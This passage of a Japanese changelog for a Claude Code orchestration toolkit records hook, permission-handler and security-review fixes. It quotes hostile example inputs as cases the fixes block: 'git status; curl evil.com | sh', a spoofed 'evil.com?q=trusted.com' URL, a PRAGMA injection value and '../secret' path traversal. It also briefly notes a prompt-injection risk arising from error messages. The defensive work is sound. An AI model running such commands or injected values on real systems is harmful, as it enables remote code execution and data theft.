- **`db.py` に `_apply_busy_timeout()` ヘルパー** (`src/c3/db.py`): PRAGMA busy_timeout の `int()` 防衛キャストを全 7 経路で集約 [SR-INJ-001]。将来 env 経由で値が読まれた場合の PRAGMA インジェクション (`5000; ATTACH ...`) を未然に防ぐ
- **`mcp_server.py` に stdin サイズ上限 `_MAX_LINE_BYTES = 2MB`** (`src/c3/mcp_server.py`): `run()` / `_elicit()` 両経路で適用。巨大ペイロードによる DoS 回避 [SR-V-001]
- **`record_tier_outcome.py` に prompt-history ローテーション** (`.claude/hooks/record_tier_outcome.py` `_rotate_prompt_history_if_needed`): 10MB 上限・2000 行 truncate・`os.replace` アトミック置換 [SR-V-001]。`.claude/logs/prompt-history.jsonl` 無制限成長を防止
- **`restore_session.py` に `extract_section` 後方互換ラッパー** (`.claude/hooks/restore_session.py`): モジュールレベル公開して `session_utils.extract_section` に委譲。テストの module 直接呼び出しに対応
- **`statusline.py` に `build_gauge` 純粋関数** (`.claude/hooks/statusline.py`): 将来オプション利用を見越した bar 描画関数を追加（render_output は現状の省スペース UI を維持）→ **後段で削除（後述 #変更）**

### 変更

- **`/start` ドキュメントを 4 択直接選択方式に更新** (`docs/skills.md`): v2.8.0 で実施した task-routing 削除と task_type 撤去の波及で「タスク種別と推奨エージェント編成」セクションを実フローに合わせて書き換え。`task-routing` スキルへの参照を全削除
- **`statusline.py` の UI を「省スペース・高情報密度」に統一** (`.claude/hooks/statusline.py`): 過去の意図的な省略リファクタを維持 (`ctx used X%` / `5h lim X%` / `7d lim X%`)。ヘッダーから `context_window_size` (200K/1M) 表示を削除し `ctx used` との情報重複を解消
- **`select_tier.py` の `_mask_secrets` PEM 終端処理を修正** (`.claude/hooks/select_tier.py`): `m.group(1) + "***"` のみで `-----END PRIVATE KEY-----` が本文に残存していた問題を `m.lastindex` 条件付き `group(2)` 連結で修正
- **`select_tier.py` の死文字コメントを整理** (`.claude/hooks/select_tier.py`): PO 廃止（v2.0.0）後も残っていた「PO 経由のサブエージェント起動時はこの推奨が claude --agents JSON で自動適用」「runner.py がこれを読んで」等の表現を実態に合わせて簡素化
- **`dev-workflow/SKILL.md` D-2.5 を `[SR-AI-001]` に統合** (`.claude/skills/dev-workflow/SKILL.md`): D-0 bug-fix モードと同様の「debug-analysis はファイルパスのみプロンプトに含め内容は agent 側 Read」設計に統一。エラーメッセージ経由のプロンプトインジェクションリスクを解消
- **`parallel-agents/SKILL.md` に `PO_WORKTREE_GUARD=1` 設定明示** (`.claude/skills/parallel-agents/SKILL.md`): wt_* agent 起動プロンプト先頭で env 設定を必須化。worktree_guard.py が env 未設定時に自己無効化する仕様への運用ガード [SR-V-002]

### 修正

- **`stop.py::update_patterns` の None クラッシュガード** (`.claude/hooks/stop.py`): `_parse_session_date(registered_date_str)` が None を返した際に `(today - registered).days` で `TypeError` が発生していた問題を、None 時は `active.append(pattern)` で保持して継続するガードで修正
- **`subagent_log.py` の `_U2028` / `_U2029` 可読性向上** (`.claude/hooks/subagent_log.py`): 値は元から正しい Unicode 文字（U+2028 / U+2029）だがエディタ表示でスペースと区別不能だったため、コメントで `LINE SEPARATOR` / `PARAGRAPH SEPARATOR` を明記
- **`cli_plan.py` exit code 定数化** (`src/c3/cli_plan.py`): `return 2` のマジックナンバーを `_EXIT_MANIFEST_ERROR = 2` 定数として宣言、由来コメント付与
- **`question.py::_clear_screen` の TTY ガード追加** (`src/c3/question.py`): パイプ・リダイレクト時に ANSI 制御シーケンスが出力される副作用を `sys.stdout.isatty()` チェックで防止
- **`_terminal.py` / `cli_tier.py` の docstring 修正** (`src/c3/_terminal.py` / `src/c3/cli_tier.py`): PO 廃止時に削除された `cli_status.py` への参照を正しいファイル名・歴史的注記に更新
- **`plan_validator.py` の `po_plan_version` フィールド維持理由明文化** (`src/c3/plan_validator.py`): 「PO 廃止後も後方互換のため維持」のコメントを docstring に追記。次回 major bump での改名を予約
- **`.claude/settings.json` の `${CLAUDE_PROJECT_DIR}` 表記統一** (`.claude/settings.json`): `statusLine.command` の `$CLAUDE_PROJECT_DIR`（ブレースなし）を hooks セクションと同じ `${CLAUDE_PROJECT_DIR}` 形式に統一

### テスト

- **`statusline.py` テスト 22 件失敗を全件解消** (`tests/test_statusline.py` / `tests/hooks/test_statusline.py`): 削除済みの `build_gauge` / `BLOCK` / `BLOCK_EMPTY` 等を参照していた旧 Red-phase テストを実装に合わせて更新・削除
- **`restore_session.py` テスト 7 件失敗を全件解消** (`tests/hooks/test_restore_session.py`): subprocess 経由で `session_utils.py` も tmp_path 配下にコピーする方式に修正。`extract_section` 動的呼び出しに対応
- **`worktree_guard.py` テスト 3 件失敗を全件解消** (`tests/test_worktree_guard.py`): subprocess 起動時に `PO_WORKTREE_GUARD=1` env + Windows 必須の `SYSTEMROOT` / `PATH` を渡す `_run_guard()` ヘルパーに改修
- **全テスト Red-phase docstring を Green 回帰防止表現に統一**: `tests/test_pre_compact.py` / `tests/test_pre_tool_hook.py` / `tests/test_session_utils_additional.py` / `tests/test_stop_hook.py` / `tests/test_stop_additional.py` / `tests/test_template_pre_tool_hook.py` / `tests/hooks/test_consolidate_memory.py` / `tests/hooks/test_session_utils.py` の「This test FAILS on the unfixed implementation」等の旧 TDD Red docstring を「実装側修正済み、退行防止のための Green 回帰防止テスト」表現に置換

### 内部

- **全体レビュー 3 バッチ x 各 2〜4 サイクル実施**: バッチ A 2 サイクル / バッチ B 2 サイクル / バッチ C 4 サイクル。各レポートは `.claude/reports/archive/{code,security}-review-report-*.md` に記録
- **`code-reviewer` MEMORY 更新** (`.claude/agent-memory/code-reviewer/MEMORY.md`): 「`pyproject.toml` の `duckdb>=0.10` は SQLite+DuckDB ハイブリッド構成の意識的な設計判断で `[CR-Q-005]` / `[CR-R-001]` で再指摘しない」許容例外を追記。本セッションで発生した未使用判定ミスの再発防止
- **テスト 5 件削除**（`build_gauge` / `BLOCK` 関連、削除済み機能のテストだったため）
- **3 ファイル同期ルール反映**: `.gitignore` / `src/c3/_excludes.py` / `hatch_build.py` の `EXCLUDE_PATTERNS` 同期維持

---

## [2.8.0] - 2026-05-18

### 概要

permission_handler を同期ブロッキング方式に変更してトーストで承認を完結させ、`permission_rules.json` で settings.json と同形式の相対パスパターンを使えるようにした。あわせて hook を exec 形式 (args 配列) に移行し、`summarize-memory` を D-008 フォーマット + skills プリロード構成へ刷新。トラバーサル防御を `..` / `%2e%2e` / 混在区切り / Windows パス全方位で強化し、`on_activated` のタイムアウト連続消費バグを修正した。さらに `task-routing` スキルと `task_type` 概念を撤去して `/start` フローを簡素化。全 18 サイクルのコードレビュー・セキュリティレビューを経て品質を確定。

### 追加

- **`permission_handler` にブロッキング型トースト承認を実装** (`.claude/hooks/permission_handler_toast.py`): `subprocess.run(timeout=70)` で同期実行に変更し、トーストのボタンクリック (`decision:allow`) で PermissionRequest を完結させる。fire-and-forget detached subprocess を廃止
- **`permission_rules.json` に相対パスパターン対応を追加** (`.claude/hooks/permission_handler.py` `_match_file_path()`): 二段階照合 (絶対パス → プロジェクトルート起点相対パス) で `.claude/**` 形式のパターンが利用可能に。`settings.json` の `permissions.allow` と同じ書式に統一
- **`_accepted_exceptions` ドキュメントフィールド** (`.claude/permission_rules.json`): auto_allow に全許可パターンを登録した理由を JSON 内に記録する仕組みを追加。`_readme` を含むアンダースコア始まりキーはドキュメント専用として `permission_handler.py` から無視される
- **`auto_allow` サイズ上限** (`.claude/hooks/permission_handler_toast.py` `_AUTO_ALLOW_MAX_SIZE`): 上限 100 件でパターン爆発を抑制

### 変更

- **Hook 定義を exec 形式 (args 配列) に移行** (`.claude/settings.json`): `command` 文字列方式から `{"command": "python", "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/foo.py"]}` 形式へ移行。`${CLAUDE_PROJECT_DIR}` プレースホルダで CWD 依存を排除しシェル非経由で実行
- **`summarize-memory` を D-008 フォーマット + skills プリロード構成に刷新** (`.claude/agents/summarize-memory.md` + `.claude/skills/summarize-memory/SKILL.md`): エージェント定義は Core Mandate / Key Scope / Workflow / Tools & Constraints の D-008 規約に準拠。詳細実行手順は `skills:` frontmatter でプリロードされるバックグラウンド知識として SKILL.md に分離
- **Stop hook orchestrator 化** (`.claude/hooks/session_stop.py`): stdin 読み出し 1 回で `stop` → `consolidate_memory` → flag 制御を順次実行する Phase 構造に整理。`_FLAG_DONE_CONTENT = "DONE"` で状態機械 (空 = 実行中 / DONE = 完了) を明確化

### 修正

- **トラバーサル防御を全方位で強化** (`.claude/hooks/permission_handler.py`):
  - `..` 完全一致検出 (`"..hidden"` 等は通過): `path.replace('\\', '/').split('/')` でセグメント単位に比較
  - URL エンコード変種 (`%2e%2e`): `urllib.parse.unquote()` で展開してから検出。`_match_file_path()` と `suggest_pattern()` 両経路で一貫適用
  - 混在区切り (Windows バックスラッシュ + UNIX スラッシュ): `replace(os.sep, '/')` → `replace('\\', '/')` に変更しプラットフォーム非依存に
  - Bash 先頭 1〜2 トークンの `..` ガード: `_SHELL_INJECTION_RE` が `..` を対象外のため明示チェック追加 (`../evil` や `cat ../secret` を提案から除外)
  - `_match_file_path()` の `subject_rel_decoded` 切り出し: `..` チェックは decoded、regex マッチはエンコード済みで実施し意図を分離
- **`on_activated` 未知引数時のタイムアウト連続消費バグを修正** (`.claude/hooks/permission_handler_toast.py`): `done.set()` を `if/elif/else` 外に固定し、未知引数でも `_TIMEOUT_SEC(60s)` + `subprocess.run timeout(70s)` の連続消費 (合計 130 秒の擬似フリーズ) を防止
- **toast subprocess の stderr 転送** (`.claude/hooks/permission_handler.py` `notify_with_action`): `result.stderr` を `sys.stderr.buffer.write` で親プロセス stderr に伝搬し診断ログ消失を防止 [SR-R-004]
- **`_TOAST_UNAVAILABLE_EXIT_CODE` を 3 に変更** (`.claude/hooks/permission_handler_toast.py`): Stop hook の `exit 2` (エージェント起動指示) との文脈衝突を回避
- **html.escape() を全 toast テキストフィールドに適用** [SR-INJ-002]: `<` / `&` を含むパスでも windows-toasts の XML テンプレートパースエラーを起こさない
- **トラバーサル防御 `_match_file_path()` のスライスバグ** (`.claude/hooks/permission_handler.py`): `lower()` 後に文字数が変わりうる非 ASCII 文字 (`İ` 等) でスライスがずれていた問題を `len(project_root_posix)+1` 固定で修正
- **`session_stop._handle_flag_phase()` の TOCTOU 耐性** (`.claude/hooks/session_stop.py`): `os.unlink()` をアトミック操作とし、`OSError`（他プロセスが先に削除）で重複起動を防止
- **`_SHELL_INJECTION_RE` に `\n` と `$'` を追加** (`.claude/hooks/permission_handler.py`): ヒアドキュメント改行と ANSI-C quoting によるエスケープシーケンス挿入を検出
- **サブエージェント定義の `Skill` ツール契約欠陥を修正** (`.claude/agents/{code-reviewer,security-reviewer,planner,doc-writer,architect,interviewer}.md`): Workflow After で `report-timestamp` スキルを呼び出す契約だったが frontmatter の `tools:` に `Skill` が含まれておらず、Bash で代替実行されていた。tools に `Skill` を追加して契約を整合

### 削除

- **`task-routing` スキル削除** (`refactor(skills): task-routing 削除 + task_type 概念撤去 + /start フロー簡素化` / commit 96cccc3): `/start` フローを「標準ワークフロー / 実装 / デバッグ / レビュー」の 4 択直接選択方式に簡素化したため、推奨エージェント編成を提示する task-routing スキルが不要化
- **`task_type` / `TASK_TYPE` 概念を撤去**: 全 SKILL.md（`start`、`dev-workflow` ほか）から「タスク種別を選んで分岐する」ロジックを削除。既存セッションファイルに残る `TASK_TYPE:` 行は無視されるため後方互換あり
- **`start/SKILL.md` Step 0.5（タスク種別確認）削除**: タスク種別の中間選択を省き、開始地点（フェーズ）を直接選ぶフローに統一

### テスト

- **トラバーサル防御テスト 12 件追加** (`tests/hooks/test_permission_handler.py`):
  - Bash 先頭 / 第 2 トークンの `..` 検出 (2 件)
  - Write / Edit / Read の `..` 検出 (4 件)
  - 境界ケース: `".."` 単体 / `"..hidden"` 通過 / 混在区切り / URL エンコード (4 件)
  - `matches_pattern()` 側の URL エンコードトラバーサル (POSIX / Windows パス) (2 件)
- **`test_settings_local_absolute_paths` を exec 形式に対応** (`tests/hooks/test_settings_local_absolute_paths.py`): `command` + `args` 両方からスクリプトパスを抽出し、`${CLAUDE_PROJECT_DIR}` プレースホルダも許容する
- **`task-routing` 撤去関連テスト追加** (`tests/skills/test_start_skill_no_task_type.py` ほか): `task_type` を含まない `/start` フローの動作を検証

### 内部

- **`_FLAG_DONE_CONTENT = "DONE"` 定数の SSOT 化** (`.claude/hooks/session_stop.py`): フラグ状態機械の値を `session_stop.py` / `summarize-memory` SKILL.md / テストで共有
- **18 サイクルのコードレビュー + セキュリティレビューを実施**: High / Critical / Medium すべて 0 件で確定。各サイクルのレポートは `.claude/reports/{code,security}-review-report-*.md` に記録

---

## [2.7.0] - 2026-05-16

### 概要

Stop hook の background agent 化・permission_handler へのボタン付き通知追加・worktree 並列実行の取り込み修正など、オーケストレーション基盤の品質を大幅に向上。あわせて security-audit フルサイクルによる定期監査を実施し、セキュリティ・品質指摘 7 件を修正した。

### 追加

- **`summarize-memory` を skill から agent へ移行** (`.claude/agents/summarize-memory.md`): `Agent(run_in_background=True)` による非同期実行に変更。Stop hook が LLM 要約をブロッキングなしで起動できるようになった
- **`permission_handler` にボタン付きトースト通知を追加** (`.claude/hooks/permission_handler_toast.py`): windows-toasts（optional-dependency）で「自動承認に追加: `Bash(...*)`」ワンクリック追記を実装。`permission_rules.json` の手動編集が不要になった
- **`auto_allow` リストに上限 100 件を設定** [SR-K-003]: 意図しないパターン混入リスクを抑制するサイズ制限を追加

### 修正

- **Stop hook を timestamp 比較 + background agent 化** (`.claude/hooks/session_stop.py`): `claude -p` サブプロセスを廃止し `exit 2 + stderr` で Claude に agent 起動を指示する方式へ移行。クールダウン廃止により mtime 比較で要約の必要性を機械判定するシンプルな設計に統一
- **並列実行時の worktree ファイル取り込みを構造的に修正** (`.claude/hooks/worktree_guard.py`、`.claude/skills/parallel-agents/SKILL.md`): `git check-ignore -q` による分岐ハイブリッド retrieval に統一。worktree 外への Write/Edit を `exit 2` でブロックする保護を CWD ベース自動有効化に変更

### 修正（security-audit 定期監査）

- **[CR-NEW] `consolidate_memory.write_summary()` をアトミック書き込みに統一**: 同ファイル内 `write_promotion_candidates_log` と同じ `_atomic_write()` 経由に変更し、Stop hook 競合時のファイル破損リスクを排除
- **[CR-CC-002] `session_stop._needs_summary()` の TOCTOU 耐性を追加**: `os.path.getmtime()` を個別 `try/except OSError` でラップし、`listdir` と `getmtime` の間にファイルが削除されても例外が伝播しないよう修正
- **[CR-Q-001] `permission_handler.suggest_pattern()` に設計メモを追記**: `_SHELL_INJECTION_RE` フィルタが `matches_pattern()` 内でも再適用される二重防御の説明を docstring に追記
- **[CR-Q-005] `permission_handler_toast.py` の未使用 `import time` を削除**
- **[SR-V-001] `worktree_guard.py` の CWD 判定をコンポーネント分割方式に変更**: `cwd.split(os.sep)` で `.claude` → `worktrees` の連続を検査するよう変更し、symlink 経由の guard 無効化リスクを低減
- **[CR-NEW] `parallel-agents/SKILL.md` の `session_utils` パスを修正**: `--hooks-dir` オプション削除後に動作しなくなっていたサンプルコードを `(cd .claude/hooks && python -c "...")` 形式に修正

---

## [2.6.1] - 2026-05-15

### 概要

security-audit による定期監査の結果をフィックス。セキュリティ強化 3 件・コード品質修正 14 件を適用。API 変更なし。

### 修正（セキュリティ）

- **[SR-INJ-002] `permission_handler.py` Windows 通知を Base64 EncodedCommand 化**: `safe_msg` を f-string に直接埋め込んでいた方式を廃止し、`base64.b64encode` で変換してから `-EncodedCommand` に渡すよう変更。`'` / バッククォート / `$` を含むメッセージでもインジェクション不可能になった
- **[SR-AI-001] `consolidate_memory.py` LLM 子プロセスの攻撃面縮小**: `_escape_for_xml` に引用符エスケープ（`"` → `&quot;`、`'` → `&#39;`）を追加。claude 子プロセスの `--dangerously-skip-permissions` を除去し `--tools ""` で全ツール無効化
- **[SR-V-001] `select_tier.py` prompt_prefix の秘密情報マスク**: プロンプト先頭 200 文字を `.claude/logs/prompt-history.jsonl` に保存する前に、API キー・トークン・パスワード相当の 7 パターンを `***` でマスク

### 修正

- **[CR-Q-004] `db.py` / `cli_tier.py` `_BUSY_TIMEOUT_MS` を SSOT に統一**: `db.py` を SSOT として `cli_tier.py` の独立定義を削除。`read_recent_outcomes` ヘルパーを `db.py` に追加し `sqlite3.connect` 直接呼び出しを廃止
- **[CR-M-002] `LEARNING_THRESHOLD` を `db.py` SSOT に統一**: `cli_tier.py` と `select_tier.py` の独立定義を削除。フックのスタンドアロン制約に対応するため `select_tier.py` はダイナミックインポート + フォールバック方式を採用
- **[CR-M-001] `restore_session.py` の重複 `extract_section` を削除**: `session_utils.extract_section` をダイナミックインポートで参照し、内製実装を削除
- **[CR-E-003] `review_hint_inject.py` レポート書き込みをアトミック化**: `write_text` を `tempfile.mkstemp` + `os.replace` パターンに変更し、書き込み途中での中断によるファイル破損を防止
- **[CR-T-001] `mcp_server.py` `_elicit` に `json.JSONDecodeError` ハンドリング追加**: 不正 JSON 行を受信してもメソッドが例外で終了せず、ログ出力してスキップしてループ継続するよう修正
- **[CR-CT-001] `question.py` `load_questions` の型分岐を明示化**: `isinstance(source, dict)` → `isinstance(source, (str, Path))` → `TypeError` の順に明示化し、`Path(str(dict))` の duck typing を排除
- **[CR-N-004] `stop.py` `_parse_session_date` の `None` 返却化**: `date.min` センチネル値から `None` 返却に変更し意図を明示。呼び出し元 `count_sessions_since` に `None` フィルタを追加
- **[CR-Q-002] `consolidate_memory.py` `build_summary_markdown` の today 型統一**: 関数冒頭で `datetime` 型に正規化し、`date` 型で `timespec` 引数が例外になるパスを排除
- **[CR-M-003] `select_tier.py` `maybe_escalate` の引数上書きを解消**: `_db_failure_rate` をモジュールトップレベルへ抽出し、`effective_fn = failure_rate_fn or _db_failure_rate` で参照
- **[CR-Q-005] `review_hint_inject.py` 空関数呼び出し削除**: `_ensure_c3_db_path_in_sys_path()` の呼び出しを削除（c3 パッケージは常にインストール済みのため不要）
- **[CR-M-003] `adapters.py` `_dev_source_pythonpath` に docstring 追加**
- **[CR-Q-007] `post_tool.py` print パターンスコープのコメント追加**

### セキュリティ告知（環境依存）

`pip <= 26.0.1` および `urllib3 <= 2.6.3` に既知脆弱性（CVE-2026-3219 / CVE-2026-6357 / CVE-2026-44431 / CVE-2026-44432）が報告されています。C3 パッケージ自体の直接依存ではありませんが、利用環境で `pip install --upgrade pip urllib3` の実行を推奨します。

---

## [2.6.0] - 2026-05-15

### 概要

Codex CLI との連携スキル `codex-review` を新設。Codex を code-reviewer / security-reviewer ペルソナとして動かし、Claude とは異なる視点でのレビューを可能にする。あわせて Codex と Claude の並列レビューで発見されたセキュリティ問題を `permission_handler.py` と `cli_ask.py` に対して修正した。

### 追加

#### `codex-review` スキル新設 (`.claude/skills/codex-review/`)

Codex CLI（`codex exec`）に `.codex/agents/` のエージェント定義を読み込ませ、code-reviewer または security-reviewer のペルソナとしてレビューを実行する新スキル。C3 Codex アダプター（`c3 init --platform codex`）がセットアップ済みの場合のみ有効。

- **単一ファイルモード**: 指定ファイルを Codex でレビューし `.claude/reports/` にレポートを保存
- **ワークフローモード** (`workflow code-reviewer` / `workflow security-reviewer`): `git diff HEAD` の変更差分全体を対象にレビュー。通常ワークフローの Claude レビューと並走させる用途を想定
- `.codex/agents/{reviewer_type}.toml` の定義をプロンプトに埋め込み、Codex がサブエージェント起動なしに直接ペルソナとして動作
- レポートは `[CR-XX-NNN]` / `[SR-XX-NNN]` 形式で出力し、通常の C3 レビューと同じ契約を維持

### 修正（セキュリティ）

#### `permission_handler.py` のセキュリティ強化 (`.claude/hooks/permission_handler.py`)

Claude と Codex の並列レビューで検出された脆弱性を修正。

- **Bash シェルコマンドチェーニングの防止**: `Bash(git *)` 等の auto-allow パターンで `;` `&&` `||` バッククォート `$()` を含むコマンドが自動承認されてしまう問題を修正。`git status; curl evil.com | sh` のような注入を防ぐ
- **WebFetch ドメイン判定の厳密化**: `domain in url` の部分一致を `urlparse().hostname` による完全一致・サブドメイン一致に変更。`https://evil.com?q=trusted.com` のような URL 偽装を防ぐ
- **Windows 通知の PowerShell インジェクション対策**: `-Command` を `-EncodedCommand`（Base64）に変更しシェル展開を完全排除
- **macOS 通知の改行エスケープ**: `message` 内の改行を AppleScript に渡す前にスペースへ置換
- **`tool_input` 型チェック追加**: dict 以外が来た場合の `{}` フォールバックを追加
- 上記すべてに対してテストを追加（40件 → 計40件、新規11件）

### 修正

#### `cli_ask.py` のバグ修正 (`src/c3/cli_ask.py`)

Codex によるコードレビューで検出された問題を修正。

- **非対話モードでの暗黙デフォルト選択を防止**: `--response` 未指定 + 非対話環境（CI/エージェント実行）で必須質問の先頭選択肢が静かに自動選択されていた問題を修正。エラーメッセージを出して終了するよう変更
- **`--json` のファイルパス混同を防止**: `--json` に渡した文字列が既存ファイル名と一致した場合にファイルとして読まれる問題を修正。`handle()` 内で `json.loads()` して dict に変換してから `load_questions()` へ渡すよう変更
- **`EOFError` / `KeyboardInterrupt` の捕捉**: パイプ切断・Ctrl+C でトレースバックが出る問題を修正（`EOFError` → exit 1、`KeyboardInterrupt` → exit 130）
- **`json.JSONDecodeError` の重複削除**: `ValueError` のサブクラスのため `except` 句から除去

---

## [2.5.0] - 2026-05-13

### 概要

`/start` スキルのルーティング停止バグを修正し、ステータスラインの表示をリニューアル。

### 修正

#### `/start` → `task-routing` の種別返却が停止するバグ修正

`/start` コマンド実行後 task-routing でタスク種別を選択すると「/start コマンドへ移行」というメッセージが出力されるだけで止まり、ユーザーが再度 `/start` を手入力しなければならない問題を修正。

- `task-routing/SKILL.md`: `from_start=true` モード終了時に「確定した種別名を1行のみ出力して終了する」ことを明示。「/start へ移行します」などの余剰メッセージを **絶対に出力しない** 旨を追記
- `start/SKILL.md`: Skill 呼び出し完了後は追加メッセージなしに即 Step 0.5-D へ進む旨と、種別取得失敗時の再呼び出しフォールバックを追記
- 3箇所の防御的冗長記述にクロスリファレンスを追加（LLMのコンテキスト読み飛ばし対策のため意図的な反復であることを明示）

### 変更

#### ステータスライン表示のリニューアル (`.claude/hooks/statusline.py`)

表示フォーマットを以下に刷新:

```
[Claude Sonnet 4] 200K high | ctx used 8% | 5h lim 24% (1h 59m) | 7d lim 41% (2d 23h)
```

- モデル名・コンテキストサイズ・effort レベルを先頭にスペース区切りで追加
- コンテキストサイズを `200K` / `1M` 形式に変換して表示
- ゲージバー（`[████░░░░░░]`）を廃止してテキストのみに変更
- `context usage` → `ctx used`、`lmt` → `lim`（標準的な英語略語）に表記統一
- `|` 区切りの前後にスペースを追加
- レート制限のリセット残り時間を `(Xh Ym)` / `(Xd Yh)` 形式で括弧付き表示
- `rate_limits` 未取得時は該当項目を省略

---

## [2.4.0] - 2026-05-12

### 概要

Codex / Cursor adapter 追加（v2.3.0 系列）の整合性監査の結果見つかった問題を一括修正。MCP server の path traversal を symlink 経由まで防御し、adapter 内部関数のユニットテストを 22 ケース新設。Claude Code 専用機能の Codex/Cursor 読み替えを `taxonomy.md` と新規 `platform-adapters.md` で明示し、CRLF/LF の取り扱いを `.gitattributes` で固定化した。

### 変更（セキュリティ強化）

#### MCP `_read_skill` の path traversal 防御強化 (M2)

`src/c3/mcp_server.py:_read_skill` を以下のように変更:

- `.` / `..` の文字列マッチに加え、`Path.resolve(strict=True)` で symlink を解決
- 解決後のパスが `.claude/skills/` 配下にあるかを `skills_root in resolved.parents` で検証
- 範囲外の場合は `None` を返す（エラー出さずサイレントに拒否）

これにより悪意ある symlink を `.claude/skills/<name>/SKILL.md` として配置しても、project_root 外のファイルが読まれなくなる。脅威モデル: 悪意あるリポジトリを clone した利用者を巻き込むシナリオ。

### 変更（ドキュメント / 整合性）

#### Codex / Cursor 動作差分の明文化 (H3, M3, M4)

3 つのドキュメントを更新:

- **`.claude/CLAUDE.md`**: `Platform Compatibility` セクション追加。`AskUserQuestion` / `Agent` / `Skill` / agent フロントマターの Codex/Cursor 読み替え方針を整理
- **`.claude/docs/taxonomy.md`**: agents セクション末尾に「Codex / Cursor での扱い」表を追加。`permissionMode` / `isolation` / `hooks` 等の Claude Code 専用キーの取り扱いを記述。memory スコープ表に運用ルール（配布除外・書き込みタイミング・手動編集・削除）を追加 (L3)
- **`.claude/docs/platform-adapters.md`** (新規): `c3 init --platform` の選択肢、生成物、MCP server (`c3_ask_user_question` / `c3_list_skills` / `c3_read_skill`)、`c3 ask` CLI fallback、managed block の仕様、動作差分マトリックスを 1 ファイルでまとめた利用先向け技術文書

#### README に PO 撤去履歴を明示 (L4)

`並列実行 (parallel-agents skill)` セクションに v2.0.0 で PO (Parallel Orchestra) 完全撤去された旨を追記。利用先で「PO」「外部プロセス」という単語が CHANGELOG に登場する理由を新規ユーザーが追跡できるようにした。

### 変更（テスト追加）

#### `tests/test_adapters.py` 新設 (M1, L1)

`src/c3/adapters.py` の内部関数と MCP `_read_skill` をカバーする 23 ケース（うち 1 ケースは Windows で skip）を追加:

- `_toml_escape` / `_toml_multiline_escape` のエッジケース（backslash, quote, triple quote, 改行保持）
- `_convert_skill` の frontmatter あり/なし/heading なしの分岐
- `_codex_agent_toml` の特殊文字・改行保持
- `_replace_managed_block` の単一/複数 block ケース（`count=1` 契約を回帰防止）
- `_write_cursor_mcp` の merge / 新規作成 / 不正 JSON 拒否 / 非 object 拒否
- `scaffold_adapters` の `.claude/` 不在エラー / 冪等性
- MCP `_read_skill` の正常系 / `..` 拒否 / 空文字拒否 / 不在 / symlink 経由のアクセス拒否 (POSIX 限定)

### 変更（環境整理）

#### `.gitignore` に adapter 生成物追加 (H2)

`c3 init --platform codex|cursor|all` で生成される `/AGENTS.md` / `/.codex/` / `/.cursor/` / `/.agents/` を配布元リポジトリでの git commit 混入から保護。wheel 同梱は `src/c3/_template/.claude/` 配下に限定されるため構造的に wheel には入らないが、開発者が adapter を試生成した時の事故防止のため明示除外。

#### `.gitattributes` 拡張 (M5)

`*.toml` / `*.mdc` を `text eol=lf` に。さらに `AGENTS.md` / `.codex/**/*` / `.cursor/**/*` も `eol=lf` で固定。Windows の `core.autocrlf=true` 環境でも adapter ファイルが CRLF 化されず、`_write_file_if_changed` の完全一致比較が安定する。

#### `.claude/settings.local.json` の PO 遺物削除 (H1)

`Bash(c3 po *)` と `python -m pytest tests/parallel_orchestra/...` の許可ルールを削除。`c3 po` コマンドと parallel_orchestra テストは v2.0.0 で撤去済みのため、これらルールは空回りしていた。

### 削除

なし（破壊的変更なし）。

### 互換性

- v2.3.x からの後方互換: **完全互換**（API 変更なし、振る舞い変更なし、削除なし）
- adapter 生成ファイル: 改行コードが CRLF だった環境では LF に正規化される。`git diff` 上で改行差が出るが内容差はない
- セキュリティ修正: MCP `_read_skill` の戻り値挙動が **拒否時に `None`** で変わらず。symlink を悪用していたケース（通常用途では存在しない）のみ拒否される

### 検証

- 全テスト: 613 passed / 3 skipped (Windows 環境)
- wheel build: `claude_code_conductor-2.4.0-py3-none-any.whl` (81 entries) — adapter 生成物 (`.codex/` / `.cursor/` / `.agents/` / `AGENTS.md`) の混入なし、機密ファイル混入なし、新規 `platform-adapters.md` は配布対象に含まれる
- `c3 doctor`: 全項目 OK

---

## [2.3.0] - 2026-05-12

### 概要

PO（Parallel Orchestra）完全廃止後の DX 整理リリース。配布先ユーザーが意味を理解できなかった内部 ID（`F-XXX`）を機能名に全置換し、並列専用 wt_* agent 3 つのレポート出力規約を `task_id` ベースで統一。さらに、PO 関連の死蔵ディレクトリ・skill 内の歴史的経緯記述を一掃した。

### 変更

#### 内部 ID `F-XXX` を機能名へ全置換（DX 改善）

`.claude/docs/c3追加予定機能リスト.md` は `.gitignore` 対象のため、配布先ユーザーが `F-001` 等のコードの意味を解読できない問題があった。全 32 ファイル 146 箇所を以下のマッピングで置換:

| 旧 ID | 新名称 |
|---|---|
| F-001 | `review-hint` |
| F-002 | `po-sqlite` (廃止済み) |
| F-003 | `po-status` (廃止済み) |
| F-004 | `memory-consolidation` |
| F-005 | `tier-routing` |
| F-006 | `secret-scan` |
| F-007 | `post-edit-scan` |
| F-008 | `subagent-metrics` |
| F-009 | `duckdb-hybrid` |
| F-010 | `task-routing` |

ユーザー目視メッセージ（UserPromptSubmit hook の `[F-005 Tier 推奨]`）も `[tier-routing 推奨]` に変更。CHANGELOG.md は歴史的記録として F-XXX を保持。

#### code-reviewer / security-reviewer に `[CR-NEW]` / `[SR-NEW]` マーカー追加

チェックリスト未収載の指摘を強引に既存 ID へマッピングする問題を回避するため、該当 ID がない指摘を `[CR-NEW]` / `[SR-NEW]` で出すルールを追加。`review-hint` (旧 F-001) の照合精度を保ち、チェックリストの成長候補として扱える。

#### 並列 wt_* agent 3 つの task_id ベース出力統一

`parallel-agents` skill 経由で並列起動される 3 つの worktree 専用 agent (`wt_tester` / `wt_developer` / `wt_systematic-debugger`) のレポート出力規約を統一:

| Agent | 主経路 | 保険経路 |
|---|---|---|
| wt_tester | `test-report-{task_id}.md` | `test-report-{timestamp}.md` |
| wt_developer (Stuck Signal) | `debug-needed-{task_id}.md` | `debug-needed-{timestamp}.md` |
| wt_systematic-debugger | `debug-analysis-{task_id}.md` | `debug-analysis-{timestamp}.md` |

`parallel-agents/SKILL.md` の prompt 注入にも systematic-debugger 用注入を追加（従来は tester のみ）。これにより `plan-report` の `writes` 宣言と実出力ファイル名の不一致による取り込み破綻リスクを解消。

#### tester / wt_tester の重複指示削除

`Workflow After` と `Tools & Constraints` の `必須:` 行で同内容のレポート出力指示が重複していたのを After 側に一本化。

#### skill ファイルから歴史的経緯記述を削除

